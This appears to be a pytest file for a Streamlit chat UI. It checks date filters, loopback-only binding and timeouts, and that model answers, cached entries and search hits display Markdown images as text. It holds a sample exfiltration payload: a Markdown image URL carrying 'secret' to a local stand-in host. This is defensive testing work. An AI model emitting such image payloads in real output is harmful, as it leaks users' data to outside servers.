"""Check ui.py with Streamlit's headless AppTest (no browser, and no API: calls fail
as if it weren't running).

Run from the project folder:
    uv run --with pytest pytest tests/test_ui.py -v
"""

import ipaddress
import json
import socket
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest
import requests
from streamlit import config
from streamlit.testing.v1 import AppTest

import ask

UI = Path(__file__).parent.parent / "ui.py"

# An image whose URL would carry data to another site as soon as the browser loads it
LEAK = "![x](http://127.0.0.1:9999/leak?d=secret)"


def no_api(*args, **kwargs):  # the Knowledge Hub tab lists the pages on every run
    raise requests.ConnectionError("no API in these tests")


def reply(data):
    resp = requests.Response()
    resp.status_code = 200
    resp._content = json.dumps(data).encode()
    return resp


def assert_no_images(at):
    bodies = [m.value for m in at.markdown]
    assert any("leak?d=secret" in body for body in bodies), "the image should still be shown, as text"
    assert not any("![" in body for body in bodies), "Markdown would load the image"


@pytest.fixture(autouse=True)
def env_file(monkeypatch, tmp_path):
    """The API's defaults, not the developer's own .env or environment (ui.py reads them too)."""
    monkeypatch.delenv("GEMINI_TIMEOUT_SECONDS", raising=False)
    monkeypatch.setattr(ask, "ENV_FILE", tmp_path / ".env")
    return tmp_path / ".env"


@pytest.fixture
def app(monkeypatch):
    monkeypatch.setattr(requests, "request", no_api)
    at = AppTest.from_file(str(UI), default_timeout=30)
    at.run()
    return at


def test_the_date_filter_starts_on_today_in_utc(app):
    [box] = [c for c in app.checkbox if c.label == "Filter by date (UTC)"]
    box.check().run()

    since, until = (d.value for d in app.date_input if d.label.startswith(("Since", "Until")))
    # Until is exclusive, so both on the same day would be an empty range
    today = datetime.now(timezone.utc).date()
    assert (since, until) == (today, today + timedelta(days=1))
    assert not app.exception


def test_the_ui_only_listens_on_this_computer(monkeypatch, tmp_path):
    # Read the settings `streamlit run ui.py` uses, without the tester's own
    # ~/.streamlit/config.toml
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(config, "_main_script_path", str(UI))
    monkeypatch.setattr(config, "_config_options", None)
    config.get_config_options(force_reparse=True)

    address = config.get_option("server.address")
    assert address, "unset, Streamlit listens on every network interface"
    assert all(ipaddress.ip_address(info[4][0]).is_loopback for info in socket.getaddrinfo(address, None))


@pytest.mark.parametrize("gemini_timeout", ["120", "300"])
def test_the_request_timeout_waits_for_the_servers_timeout(monkeypatch, gemini_timeout):
    # as in test_ask_cli.py: up to 5 Gemini calls in a row for one /ask, then a 504
    monkeypatch.setenv("GEMINI_TIMEOUT_SECONDS", gemini_timeout)
    monkeypatch.setattr(requests, "request", no_api)
    at = AppTest.from_file(str(UI), default_timeout=30).run()

    [timeout] = [n.value for n in at.number_input if n.label == "Request timeout (s)"]
    assert 5 * float(gemini_timeout) < timeout < float("inf")
    assert not at.exception


@pytest.mark.parametrize("answer, code", [
    (f"Done. {LEAK}\n\n```rust\nlet v = vec![1];\n```\n", ("let v = vec![1];", "rust")),
    # Gemini indents a list item's code as far as the item's text, and only that indent is removed
    (f"Done. {LEAK}\n\n*   Make a vector:\n\n    ```rust\n    fn main() {{\n        let v = vec![1];\n    }}\n    ```\n",
     ("fn main() {\n    let v = vec![1];\n}", "rust")),
    # a fence 4 spaces deeper than the opening one is code, like the one in this README's list
    (f"Done. {LEAK}\n\n```markdown\n1.  Add it:\n    ```rust\n    let v = vec![1];\n    ```\n```\n",
     ("1.  Add it:\n    ```rust\n    let v = vec![1];\n    ```", "markdown")),
], ids=["top-level", "in-a-list", "fence-in-the-code"])
def test_answers_are_shown_without_loading_their_images(app, monkeypatch, answer, code):
    monkeypatch.setattr(requests, "post", lambda url, json, timeout: reply(
        {"text": answer, "request_id": "r1", "cache_status": "off", "cache_hit": None}
    ))
    [prompt] = [t for t in app.text_area if t.label == "Prompt"]
    prompt.input("Explain this code")
    [send] = [b for b in app.button if b.label == "Send"]
    send.click().run()

    assert_no_images(app)
    # code is shown as it is, Rust's vec! included
    assert [(c.value, c.language) for c in app.code] == [code]
    assert not app.exception


def test_cached_answers_are_shown_without_loading_their_images(app, monkeypatch):
    entry = {"key": "ab" * 32, "expires_in_seconds": 600, "input_tokens_raw": 10,
             "input_tokens_compressed": 10, "output_tokens": 5, "text": f"Cached. {LEAK}"}
    monkeypatch.setattr(requests, "get", lambda url, timeout: reply(
        {"enabled": True, "entries": [entry], "max_entries": 100, "ttl_seconds": 3600, "semantic": {}}
    ))
    [load] = [b for b in app.button if b.label == "Load / refresh"]
    load.click().run()

    assert_no_images(app)
    assert not app.exception


def test_kb_search_hits_are_shown_without_loading_their_images(app, monkeypatch):
    hit = {"id": "notes.md#0", "score": 0.9, "page": "notes.md", "text": f"# Notes\n\n{LEAK}"}

    def api(method, url, **kwargs):
        if url.endswith("/kb/search"):
            return reply({"hits": [hit]})
        return no_api()

    monkeypatch.setattr(requests, "request", api)
    [question] = [t for t in app.text_input if t.label == "Question"]
    question.input("leak")
    [search] = [b for b in app.button if b.label == "Search"]
    search.click().run()

    assert_no_images(app)
    assert not app.exception
